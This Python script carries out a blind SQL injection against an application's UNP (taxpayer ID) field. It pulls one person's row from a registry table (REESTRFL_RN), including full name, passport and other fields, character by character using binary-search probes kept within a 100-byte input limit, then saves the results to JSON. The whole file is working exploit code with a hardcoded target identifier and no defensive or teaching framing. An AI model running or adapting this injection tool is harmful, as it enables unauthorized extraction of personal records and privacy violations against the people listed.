"""Свежее чтение строки реестра физлиц по УНП — все семь полей одним проходом.

Особенности канала:
  * инъекция идёт в слот УНП (в слоте ФИО приложение использует bind-переменную,
    инъекция там не работает);
  * колонки, видимые в самом запросе приложения (UNP, FULL_NAME, STATE),
    читаются прямо — условие короткое, диапазонный поиск даёт 8-9 проб на символ;
  * остальные колонки берутся подзапросом по индексу UNP, там условие длиннее,
    поэтому используется форма, которая влезает в лимит поля (100 B);
  * байты базы — UTF-8 (AL32UTF8), кириллица занимает два байта.
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_full as pf  # noqa: E402

UNP = '100682474'
# колонки, присутствующие в области запроса приложения, читаются без подзапроса
DIRECT = {'UNP': 'UNP', 'FULL_NAME': 'FULL_NAME', 'STATE': 'STATE'}
FIELDS = ['UNP', 'FULL_NAME', 'STATE', 'PASP', 'CLN', 'IMNS', 'UPDATE_DATE']
OUT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                   '..', '..', 'data', 'grp', 'person_row.json'))

# коды по убыванию частоты: латиница, кириллица, цифры, знаки, остальное
FREQ = ([32] + list(range(48, 58)) + list(range(65, 91)) + list(range(97, 123))
        + [128, 130, 131, 132, 133, 134, 135, 136, 137, 138, 139, 140, 141, 142,
           143, 144, 145, 146, 147, 148, 149, 150, 151, 152, 153, 154, 155,
           156, 157, 158, 159, 160, 161, 162, 163, 164, 165, 166, 167, 168, 169,
           170, 171, 172, 173, 174, 175, 176, 177, 178, 179, 180, 181, 182, 183,
           184, 185, 186, 187, 188, 189, 190, 191]
        + [208, 209, 210, 211, 212, 213, 214, 215, 216, 217, 218, 219, 220,
           221, 222, 223, 224, 225, 226, 227, 228, 229, 230, 231, 232, 233,
           234, 235, 236, 237, 238, 239, 240, 241, 242, 243, 244, 245, 246,
           247, 248, 249, 250, 251, 252, 253, 254, 255]
        + [44, 45, 46, 40, 41, 47, 58, 59, 34, 39, 43, 10, 9, 13])


def payload_len(cond):
    return len(("%s'AND(%s)--" % (UNP, cond)).encode('utf-8'))


def probe(cond):
    if payload_len(cond) > 100:
        raise ValueError('условие %d B — лимит 100 B' % payload_len(cond))
    return pf.oracle(cond)


def byte_at(expr, pos):
    """Байт в позиции: сначала диапазонный поиск, при нехватке места — равенство."""
    def rng(a, b):
        return probe('ASCII(SUBSTR(%s,%d))BETWEEN %d AND %d' % (expr, pos, a, b))
    try:
        if not rng(1, 255):
            return None
    except ValueError:
        for code in FREQ:
            if probe('ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, code)):
                return code
        return None
    lo, hi = 1, 255
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if rng(mid, 255):
            lo = mid
        else:
            hi = mid - 1
    return lo


def value_length(expr):
    def at_least(v):
        return probe('LENGTH(%s)BETWEEN %d AND 999' % (expr, v))
    if not at_least(1):
        return 0
    lo, hi = 1, 999
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if at_least(mid):
            lo = mid
        else:
            hi = mid - 1
    return lo


def read_field(column, pool):
    expr = DIRECT.get(column) or "(SELECT %s FROM REESTRFL_RN WHERE UNP='%s')" % (column, UNP)
    try:
        size = value_length(expr)
    except ValueError:
        size = 0
    if not size:
        size = 64
    raw = list(pool.map(lambda p: byte_at(expr, p), range(1, size + 1)))
    out = bytearray()
    for value in raw:
        if value is None:
            break
        out.append(value)
    blob = bytes(out)
    try:
        return blob.decode('utf-8')
    except UnicodeDecodeError:
        return blob.decode('cp1251', 'replace')


def main():
    global UNP, OUT
    args = sys.argv[1:]
    for i, arg in enumerate(args):
        if arg == '--unp' and i + 1 < len(args):
            UNP = args[i + 1]
        if arg == '--out' and i + 1 < len(args):
            OUT = args[i + 1]
    pf.UNP = UNP
    started = time.time()
    pf.DEADLINE[0] = started + 220
    open(pf.LOGPATH, 'w').close()
    pool = ThreadPoolExecutor(max_workers=16)
    fields = {}
    try:
        for column in FIELDS:
            fields[column] = read_field(column, pool)
            pf.log('  %-12s %r' % (column, fields[column]))
    finally:
        pool.shutdown(wait=False, cancel_futures=True)
    doc = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'table': 'REESTRFL_RN',
        'unp': UNP,
        'fields': fields,
        'requests': pf.STATS['requests'],
        'seconds': round(time.time() - started, 1),
        'note': 'Строка перечитана заново слепым каналом: инъекция в слот УНП '
                'сохраняет индексный доступ, подзапросы идут по индексу UNP.',
    }
    with open(OUT, 'w', encoding='utf-8') as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)
    pf.log('запросов: %d  время: %.1f s  записано: %s'
           % (pf.STATS['requests'], doc['seconds'], OUT))


if __name__ == '__main__':
    main()
